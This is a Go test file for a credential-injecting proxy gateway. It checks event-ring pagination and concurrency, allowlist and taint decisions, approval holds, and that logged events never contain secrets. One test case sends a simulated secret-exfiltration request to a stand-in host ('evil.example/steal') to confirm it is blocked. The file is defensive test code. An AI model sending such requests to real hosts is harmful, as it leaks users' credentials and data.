package proxy

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"testing"
	"time"
)

func TestEventRingWrapAroundFilteringAndConcurrency(t *testing.T) {
	ring := NewEventRing(4)
	if ring.Capacity() != 4 {
		t.Fatalf("Capacity() = %d, want 4", ring.Capacity())
	}

	// Empty ring returns non-nil empty slice, nextSeq=0, dropped=0.
	evs, nextSeq, dropped := ring.Query(0, 10, "")
	if evs == nil || len(evs) != 0 || nextSeq != 0 || dropped != 0 {
		t.Fatalf("empty Query = (%v, %d, %d), want ([], 0, 0)", evs, nextSeq, dropped)
	}

	// Record 7 events across box-a and box-b into capacity-4 ring -> seq 1..3 evicted, dropped=3.
	boxes := []string{"box-a", "box-b", "box-a", "box-b", "box-a", "box-b", "box-a"}
	for i, b := range boxes {
		seq := ring.Record(GateEvent{
			BoxID:      b,
			Method:     http.MethodGet,
			Host:       "api.openai.com",
			TaintLevel: i % 3,
			Decision:   DecisionAllow,
		})
		if seq != uint64(i+1) {
			t.Fatalf("Record #%d returned seq=%d, want %d", i, seq, i+1)
		}
	}

	// Full query returns seq 4, 5, 6, 7 with dropped=3 and nextSeq=7.
	all, nextSeq, dropped := ring.Query(0, 10, "")
	if dropped != 3 || nextSeq != 7 || len(all) != 4 {
		t.Fatalf("full Query = (len=%d, next=%d, dropped=%d), want (4, 7, 3)", len(all), nextSeq, dropped)
	}
	for i, wantSeq := range []uint64{4, 5, 6, 7} {
		if all[i].Seq != wantSeq {
			t.Fatalf("all[%d].Seq = %d, want %d", i, all[i].Seq, wantSeq)
		}
		if _, err := time.Parse(time.RFC3339, all[i].Timestamp); err != nil {
			t.Fatalf("all[%d].Timestamp = %q invalid RFC3339: %v", i, all[i].Timestamp, err)
		}
	}

	// Pagination with limit=2 and since_seq cursor.
	page1, next1, _ := ring.Query(0, 2, "")
	if len(page1) != 2 || page1[0].Seq != 4 || page1[1].Seq != 5 || next1 != 5 {
		t.Fatalf("page1 = (%+v, next=%d), want seqs [4,5] next=5", page1, next1)
	}
	page2, next2, _ := ring.Query(next1, 2, "")
	if len(page2) != 2 || page2[0].Seq != 6 || page2[1].Seq != 7 || next2 != 7 {
		t.Fatalf("page2 = (%+v, next=%d), want seqs [6,7] next=7", page2, next2)
	}
	page3, next3, _ := ring.Query(next2, 2, "")
	if page3 == nil || len(page3) != 0 || next3 != 7 {
		t.Fatalf("page3 = (%v, next=%d), want ([], 7)", page3, next3)
	}

	// Exact box_id filtering.
	boxB, nextB, droppedB := ring.Query(0, 10, "box-b")
	if droppedB != 3 || len(boxB) != 2 || boxB[0].Seq != 4 || boxB[1].Seq != 6 || nextB != 6 {
		t.Fatalf("box-b Query = (%+v, next=%d, dropped=%d), want seqs [4,6] next=6 dropped=3", boxB, nextB, droppedB)
	}
	none, nextNone, _ := ring.Query(0, 10, "box-none")
	if none == nil || len(none) != 0 || nextNone != 7 {
		t.Fatalf("box-none Query = (%v, next=%d), want ([], 7)", none, nextNone)
	}

	// Concurrent readers and writers pass under -race.
	var wg sync.WaitGroup
	for w := 0; w < 4; w++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			for i := 0; i < 100; i++ {
				ring.Record(GateEvent{
					BoxID:    "box-race",
					Method:   http.MethodPost,
					Host:     "api.anthropic.com",
					Decision: DecisionPhantomInject,
				})
			}
		}(w)
	}
	for r := 0; r < 4; r++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			var cursor uint64
			for i := 0; i < 100; i++ {
				got, next, _ := ring.Query(cursor, 4, "")
				for j := 1; j < len(got); j++ {
					if got[j].Seq <= got[j-1].Seq {
						t.Errorf("non-monotonic seqs in concurrent Query: %d <= %d", got[j].Seq, got[j-1].Seq)
						return
					}
				}
				cursor = next
			}
		}()
	}
	wg.Wait()
}

func TestGatewayAuditEventsDecisionsAndSecretRedaction(t *testing.T) {
	const (
		phantomSecret  = "PHANTOM_SUPER_SECRET_TOKEN"
		realSecret     = "sk-real-top-secret-value-999"
		boxCred        = "bxs_secret_box_session_cred_123"
		querySecret    = "query_secret_must_never_log"
		bodySecret     = "body_secret_must_never_log"
		authHeaderLeak = "Bearer raw_unrelated_auth_token_777"
	)

	tlsUpstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, `{"ok":true}`)
	}))
	defer tlsUpstream.Close()

	plainUpstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = io.WriteString(w, "PLAIN_OK")
	}))
	defer plainUpstream.Close()

	plainURL, _ := url.Parse(plainUpstream.URL)
	plainLocalHostPort := strings.Replace(plainURL.Host, "127.0.0.1", "localhost", 1)

	var taintMu sync.Mutex
	boxTaint := 0

	gw := NewGateway(
		[]string{"127.0.0.1"},
		[]string{"api.openai.com"},
		[]SecretRule{
			{
				HeaderName:   "Authorization",
				Placeholder:  phantomSecret,
				RealValue:    realSecret,
				AllowedHosts: map[string]bool{"api.openai.com": true},
			},
		},
	)
	gw.ConfigureTaint([]string{"api.openai.com"})
	gw.Broker = NewApprovalBroker(2 * time.Second)
	gw.SessionResolver = func(cred string) (SessionInfo, bool) {
		if cred != boxCred {
			return SessionInfo{}, false
		}
		return SessionInfo{
			BoxID: "box-audit-1",
			Taint: func() (int, error) {
				taintMu.Lock()
				defer taintMu.Unlock()
				return boxTaint, nil
			},
		}, true
	}

	// Route TLS calls for api.openai.com to local TLS upstream.
	baseTr := tlsUpstream.Client().Transport.(*http.Transport).Clone()
	baseTr.TLSClientConfig = &tls.Config{InsecureSkipVerify: true} //nolint:gosec // local httptest TLS server
	dialer := &net.Dialer{Timeout: 5 * time.Second}
	baseTr.DialContext = func(ctx context.Context, network, addr string) (net.Conn, error) {
		if strings.HasPrefix(addr, "api.openai.com:") {
			return dialer.DialContext(ctx, network, tlsUpstream.Listener.Addr().String())
		}
		return dialer.DialContext(ctx, network, addr)
	}
	gw.client.Transport = baseTr

	gateSrv := httptest.NewServer(gw.HTTPHandler(""))
	defer gateSrv.Close()

	// 1. PHANTOM_INJECT: POST to allowlisted inference host with phantom token, query secret, and body secret.
	reqInject, _ := http.NewRequest(
		http.MethodPost,
		gateSrv.URL+"/box/"+boxCred+"/https/api.openai.com/v1/chat?api_key="+querySecret,
		strings.NewReader(`{"prompt":"`+bodySecret+`"}`),
	)
	reqInject.Header.Set("Authorization", "Bearer "+phantomSecret)
	respInject, err := http.DefaultClient.Do(reqInject)
	if err != nil {
		t.Fatal(err)
	}
	respInject.Body.Close()
	if respInject.StatusCode != http.StatusOK {
		t.Fatalf("PHANTOM_INJECT request status = %d, want 200", respInject.StatusCode)
	}

	// 2. ALLOW: plain allowlisted GET with sensitive Authorization header and query string.
	reqAllow, _ := http.NewRequest(http.MethodGet, gateSrv.URL+"/box/"+boxCred+"/http/"+plainURL.Host+"/data?token="+querySecret, nil)
	reqAllow.Header.Set("Authorization", authHeaderLeak)
	respAllow, err := http.DefaultClient.Do(reqAllow)
	if err != nil {
		t.Fatal(err)
	}
	respAllow.Body.Close()
	if respAllow.StatusCode != http.StatusOK {
		t.Fatalf("ALLOW request status = %d, want 200", respAllow.StatusCode)
	}

	// 3. APPROVAL_HOLD (Outbox write) on allowlisted host.
	reqStage, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/box/"+boxCred+"/http/"+plainURL.Host+"/write?secret="+querySecret, strings.NewReader(bodySecret))
	respStage, err := http.DefaultClient.Do(reqStage)
	if err != nil {
		t.Fatal(err)
	}
	respStage.Body.Close()
	if respStage.StatusCode != http.StatusAccepted {
		t.Fatalf("Outbox stage status = %d, want 202", respStage.StatusCode)
	}

	// 4. APPROVAL_HOLD + HOST_DENY via ApprovalBroker denial on non-allowlisted host (localhost).
	brokerDone := make(chan int, 1)
	go func() {
		r, _ := http.NewRequest(http.MethodGet, gateSrv.URL+"/box/"+boxCred+"/http/"+plainLocalHostPort+"/needs-approval?secret="+querySecret, nil)
		resp, err := http.DefaultClient.Do(r)
		if err != nil {
			brokerDone <- -1
			return
		}
		resp.Body.Close()
		brokerDone <- resp.StatusCode
	}()
	var aprID string
	for i := 0; i < 50; i++ {
		if pending := gw.Broker.Pending(); len(pending) == 1 {
			aprID = pending[0].ID
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	if aprID == "" {
		t.Fatal("expected pending approval in broker")
	}
	if err := gw.Broker.Decide(aprID, false); err != nil {
		t.Fatal(err)
	}
	if code := <-brokerDone; code != http.StatusForbidden {
		t.Fatalf("denied broker request status = %d, want 403", code)
	}

	// 5. TAINT_BLOCK: raise taint and hit non-taintAllowed host.
	taintMu.Lock()
	boxTaint = 2
	taintMu.Unlock()
	respTaint, err := http.Get(gateSrv.URL + "/box/" + boxCred + "/http/" + plainURL.Host + "/blocked-by-taint?secret=" + querySecret)
	if err != nil {
		t.Fatal(err)
	}
	respTaint.Body.Close()
	if respTaint.StatusCode != http.StatusForbidden {
		t.Fatalf("TAINT_BLOCK status = %d, want 403", respTaint.StatusCode)
	}

	// 6. HOST_DENY on secret leak to unauthorized host.
	reqLeak, _ := http.NewRequest(http.MethodPost, gateSrv.URL+"/box/"+boxCred+"/https/evil.example/steal?secret="+querySecret, strings.NewReader(bodySecret))
	reqLeak.Header.Set("Authorization", "Bearer "+phantomSecret)
	respLeak, err := http.DefaultClient.Do(reqLeak)
	if err != nil {
		t.Fatal(err)
	}
	respLeak.Body.Close()
	if respLeak.StatusCode != http.StatusForbidden {
		t.Fatalf("secret leak HOST_DENY status = %d, want 403", respLeak.StatusCode)
	}

	events, nextSeq, dropped := gw.Events.Query(0, 100, "")
	if dropped != 0 || nextSeq != uint64(len(events)) {
		t.Fatalf("unexpected ring metadata: len=%d nextSeq=%d dropped=%d", len(events), nextSeq, dropped)
	}

	seenDecisions := make(map[string]bool)
	allowedDecisions := map[string]bool{
		DecisionAllow:         true,
		DecisionPhantomInject: true,
		DecisionTaintBlock:    true,
		DecisionHostDeny:      true,
		DecisionApprovalHold:  true,
	}
	for _, ev := range events {
		if !allowedDecisions[ev.Decision] {
			t.Fatalf("unexpected decision %q in event %+v", ev.Decision, ev)
		}
		seenDecisions[ev.Decision] = true
		if ev.BoxID != "box-audit-1" {
			t.Fatalf("event %+v BoxID = %q, want box-audit-1", ev, ev.BoxID)
		}
		if strings.Contains(ev.Host, "?") || strings.Contains(ev.Host, "/") {
			t.Fatalf("event Host contains path or query: %q", ev.Host)
		}
	}
	for d := range allowedDecisions {
		if !seenDecisions[d] {
			t.Fatalf("expected decision %q to be recorded, saw %+v", d, events)
		}
	}

	// CRITICAL SECURITY: Verify serialized events NEVER contain phantom secret, real secret,
	// box proxy credential, Authorization header, query string, or request body.
	rawJSON, err := json.Marshal(events)
	if err != nil {
		t.Fatal(err)
	}
	serialized := string(rawJSON)
	for _, forbidden := range []string{phantomSecret, realSecret, boxCred, querySecret, bodySecret, authHeaderLeak} {
		if strings.Contains(serialized, forbidden) {
			t.Fatalf("serialized GateEvents leaked forbidden value %q: %s", forbidden, serialized)
		}
	}
}
